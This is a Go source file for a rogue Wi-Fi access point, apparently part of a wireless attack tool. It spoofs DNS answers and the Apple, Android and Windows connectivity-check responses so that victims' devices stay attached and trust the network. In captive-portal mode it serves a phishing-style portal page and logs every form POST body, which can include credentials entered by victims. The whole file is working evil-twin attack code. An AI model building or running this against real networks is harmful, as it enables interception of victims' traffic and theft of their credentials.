//go:build linux

package wifi

import (
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"
)

// The captive-probe keeper keeps clients attached to a rogue AP that has no
// internet upstream: platform connectivity checks get answered (iOS "Success",
// Android 204, Windows connect test), so auto-join is not poisoned and
// traffic steering (Wi-Fi Assist, network switching) does not kick in.

// probe domains answered with the gateway IP by the keeper's DNS
var keeperLocalHosts = map[string]bool{
	// Apple CNA (hotspot-detect + fallbacks)
	"captive.apple.com":       true,
	"www.apple.com":           true,
	"www.appleiphonecell.com": true,
	"www.itools.info":         true,
	"www.ibook.info":          true,
	"www.airport.us":          true,
	"www.thinkdifferent.us":   true,
	"apple.com":               true,
	// Android / NetworkStack
	"connectivitycheck.gstatic.com": true,
	"www.google.com":                true,
	"play.googleapis.com":           true,
	"clients3.google.com":           true,
	// Windows NCSI
	"www.msftconnecttest.com": true,
	"msftconnecttest.com":     true,
}

// dns.msftncsi.com must resolve to this fixed address for the Windows check
var keeperNCSIAddr = net.ParseIP("131.107.255.255").To4()

type rogueKeeper struct {
	gw        net.IP
	portalDir string
	forward   bool
	resolver  string
	// logf is the module's info logger, used for captive portal form posts
	logf func(format string, args ...any)

	dns     *net.UDPConn
	httpLn  net.Listener
	httpSrv *http.Server
	static  http.Handler

	// served tracks which client IPs already got the portal page on a
	// connectivity probe; with an upstream, their later probes get a plain
	// "Success" so the OS validates the network and stays associated
	servedMu sync.Mutex
	served   map[string]time.Time

	wg sync.WaitGroup
}

func startRogueKeeper(gw net.IP, portalDir string, forward bool, logf func(string, ...any)) (*rogueKeeper, error) {
	k := &rogueKeeper{gw: gw, portalDir: portalDir, forward: forward, resolver: systemResolver(), logf: logf, served: make(map[string]time.Time)}
	if portalDir != "" {
		k.static = http.FileServer(http.Dir(portalDir))
	}

	dns, err := net.ListenUDP("udp", &net.UDPAddr{IP: gw, Port: 53})
	if err != nil {
		return nil, fmt.Errorf("could not bind the keeper DNS on %s:53: %v", gw, err)
	}
	k.dns = dns

	mux := http.NewServeMux()
	mux.HandleFunc("/", k.serveHTTP)
	k.httpSrv = &http.Server{Handler: mux}
	ln, err := net.Listen("tcp", net.JoinHostPort(gw.String(), "80"))
	if err != nil {
		dns.Close()
		return nil, fmt.Errorf("could not bind the keeper HTTP on %s:80: %v", gw, err)
	}
	k.httpLn = ln

	k.wg.Add(2)
	go k.dnsLoop()
	go func() {
		defer k.wg.Done()
		k.httpSrv.Serve(ln)
	}()
	return k, nil
}

func (k *rogueKeeper) Close() error {
	k.httpSrv.Close()
	k.httpLn.Close()
	k.dns.Close()
	k.wg.Wait()
	return nil
}

// probePaths are the URL paths the platform connectivity checks fetch
// directly (their domains are covered by keeperLocalHosts).
var probePaths = map[string]bool{
	"/generate_204":              true,
	"/gen_204":                   true,
	"/hotspot-detect.html":       true,
	"/library/test/success.html": true,
	"/connecttest.txt":           true,
	"/ncsi.txt":                  true,
}

// portalServedTTL is how long a client that already saw the portal keeps
// getting "Success" on its connectivity probes
const portalServedTTL = 30 * time.Minute

// portalAlreadyServed reports whether the client IP recently got the portal
// page on a probe, so its network should now validate as online
func (k *rogueKeeper) portalAlreadyServed(ip string) bool {
	k.servedMu.Lock()
	defer k.servedMu.Unlock()
	return time.Since(k.served[ip]) < portalServedTTL
}

// markPortalServed records that the client IP got the portal page
func (k *rogueKeeper) markPortalServed(ip string) {
	k.servedMu.Lock()
	defer k.servedMu.Unlock()
	if k.served == nil {
		k.served = make(map[string]time.Time)
	}
	if len(k.served) >= 256 {
		// evict the oldest entry to bound the map
		var oldest string
		var oldestAt time.Time
		for ip, at := range k.served {
			if oldest == "" || at.Before(oldestAt) {
				oldest, oldestAt = ip, at
			}
		}
		delete(k.served, oldest)
	}
	k.served[ip] = time.Now()
}

// serveSuccess answers a platform connectivity check the way a healthy
// internet connection would, so the OS marks the network as online
func serveSuccess(w http.ResponseWriter, host, path string) {
	switch {
	case path == "/generate_204" || path == "/gen_204":
		// Android / ChromeOS connectivity check
		w.WriteHeader(http.StatusNoContent)
	case host == "captive.apple.com" || path == "/hotspot-detect.html" || path == "/library/test/success.html":
		// Apple CNA expects the Success body
		w.Write([]byte("<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>"))
	case (host == "www.msftconnecttest.com" || host == "msftconnecttest.com") && path == "/connecttest.txt":
		w.Write([]byte("Microsoft Connect Test"))
	case host == "www.msftncsi.com" && path == "/ncsi.txt":
		w.Write([]byte("Microsoft NCSI"))
	case keeperLocalHosts[host]:
		// an expected probe host on an unexpected path: still a success
		w.Write([]byte("<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>"))
	default:
		w.WriteHeader(http.StatusNoContent)
	}
}

func (k *rogueKeeper) serveHTTP(w http.ResponseWriter, r *http.Request) {
	host := strings.ToLower(strings.Split(r.Host, ":")[0])
	path := r.URL.Path

	// captive portal mode: the platform checks get the portal page, so the OS
	// pops it up automatically; everything else is served from the folder
	if k.portalDir != "" {
		if r.Method == http.MethodPost {
			body, _ := io.ReadAll(io.LimitReader(r.Body, 4096))
			if k.logf != nil {
				k.logf("captive portal POST from %s to %s: %s", r.RemoteAddr, r.URL.Path, strings.TrimSpace(string(body)))
			}
		}
		if keeperLocalHosts[host] || probePaths[path] {
			// with an upstream, trap the probe only once per client: the
			// portal pops on the first check, then the OS gets a Success and
			// validates the network instead of flapping / failing rejoins
			if k.forward && k.portalAlreadyServed(clientIP(r.RemoteAddr)) {
				serveSuccess(w, host, path)
				return
			}
			k.markPortalServed(clientIP(r.RemoteAddr))
			http.ServeFile(w, r, filepath.Join(k.portalDir, "index.html"))
			return
		}
		k.static.ServeHTTP(w, r)
		return
	}

	serveSuccess(w, host, path)
}

func clientIP(remoteAddr string) string {
	host, _, err := net.SplitHostPort(remoteAddr)
	if err != nil {
		return remoteAddr
	}
	return host
}

func (k *rogueKeeper) dnsLoop() {
	defer k.wg.Done()
	buf := make([]byte, 512)
	for {
		n, client, err := k.dns.ReadFromUDP(buf)
		if err != nil {
			return
		}
		if k.logf != nil {
			name, _ := dnsName(buf, 12)
			k.logf("keeper: DNS query for %q from %s", name, client)
		}
		if reply := k.answerDNS(buf[:n]); reply != nil {
			k.dns.WriteToUDP(reply, client)
		}
	}
}

// answerDNS builds a minimal DNS response: probe domains resolve to the
// gateway (or the fixed NCSI address). With a captive portal and no upstream,
// everything resolves to the gateway (every URL opens the portal); with an
// upstream, other domains are relayed to the system resolver. Otherwise
// non-probe domains get NXDOMAIN so clients fail fast instead of retrying.
func (k *rogueKeeper) answerDNS(query []byte) []byte {
	if len(query) < 12 {
		return nil
	}
	qdCount := binary.BigEndian.Uint16(query[4:6])
	if qdCount == 0 || query[2]&0x78 != 0 { // standard queries only
		return nil
	}

	// parse the first question (name labels, no compression in queries)
	name, off := dnsName(query, 12)
	if name == "" || off+4 > len(query) {
		return nil
	}
	qType := binary.BigEndian.Uint16(query[off : off+2])
	question := query[12 : off+4]

	var answer net.IP
	if qType == 1 { // A
		switch {
		case name == "dns.msftncsi.com":
			answer = keeperNCSIAddr
		case keeperLocalHosts[name]:
			answer = k.gw
		case k.portalDir != "" && !k.forward:
			// captive portal with no upstream: every domain lands on the
			// portal page
			answer = k.gw
		}
	}

	if qType == 1 && answer == nil {
		if k.portalDir != "" && k.forward && k.resolver != "" {
			// portal with upstream: let non-portal domains resolve for real,
			// or the clients would be stranded on the portal page
			if reply := k.relayDNS(query); reply != nil {
				return reply
			}
		}
		answer = nil
	}

	out := make([]byte, 0, 512)
	out = append(out, query[0], query[1])
	flags := uint16(0x8180) // standard response, recursion available, no error
	if qType == 1 && answer == nil {
		flags |= 0x0003 // NXDOMAIN
	}
	var hdr [10]byte
	binary.BigEndian.PutUint16(hdr[0:2], flags)
	binary.BigEndian.PutUint16(hdr[2:4], 1) // qd
	if answer != nil {
		binary.BigEndian.PutUint16(hdr[4:6], 1) // an
	}
	out = append(out, hdr[:]...)
	out = append(out, question...)
	if answer != nil {
		out = append(out, 0xc0, 0x0c) // name: pointer to the question
		var ans [10]byte
		binary.BigEndian.PutUint16(ans[0:2], 1)  // type A
		binary.BigEndian.PutUint16(ans[2:4], 1)  // class IN
		binary.BigEndian.PutUint32(ans[4:8], 60) // ttl
		binary.BigEndian.PutUint16(ans[8:10], 4) // rdlength
		out = append(out, ans[:]...)
		out = append(out, answer.To4()...)
	}
	return out
}

// systemResolver returns the first nameserver from /etc/resolv.conf, or "".
func systemResolver() string {
	data, err := os.ReadFile("/etc/resolv.conf")
	if err != nil {
		return ""
	}
	for _, line := range strings.Split(string(data), "\n") {
		fields := strings.Fields(line)
		if len(fields) == 2 && fields[0] == "nameserver" && net.ParseIP(fields[1]) != nil {
			return fields[1]
		}
	}
	return ""
}

// relayDNS forwards the raw query to the system resolver and returns its
// reply verbatim, or nil on failure.
func (k *rogueKeeper) relayDNS(query []byte) []byte {
	addr := k.resolver
	if !strings.Contains(addr, ":") {
		addr = net.JoinHostPort(addr, "53")
	}
	conn, err := net.DialTimeout("udp", addr, 3*time.Second)
	if err != nil {
		return nil
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(3 * time.Second))
	if _, err := conn.Write(query); err != nil {
		return nil
	}
	buf := make([]byte, 1500)
	n, err := conn.Read(buf)
	if err != nil {
		return nil
	}
	return buf[:n]
}

// dnsName decodes a (possibly dot-separated) host name from a DNS message at
// the given offset, returning it lowercased and the offset just past it.
func dnsName(msg []byte, off int) (string, int) {
	parts := []string{}
	for off < len(msg) {
		l := int(msg[off])
		off++
		if l == 0 {
			return strings.Join(parts, "."), off
		}
		if l&0xc0 != 0 || off+l > len(msg) {
			// no compression expected in queries; bail out
			return "", off
		}
		parts = append(parts, strings.ToLower(string(msg[off:off+l])))
		off += l
	}
	return "", off
}
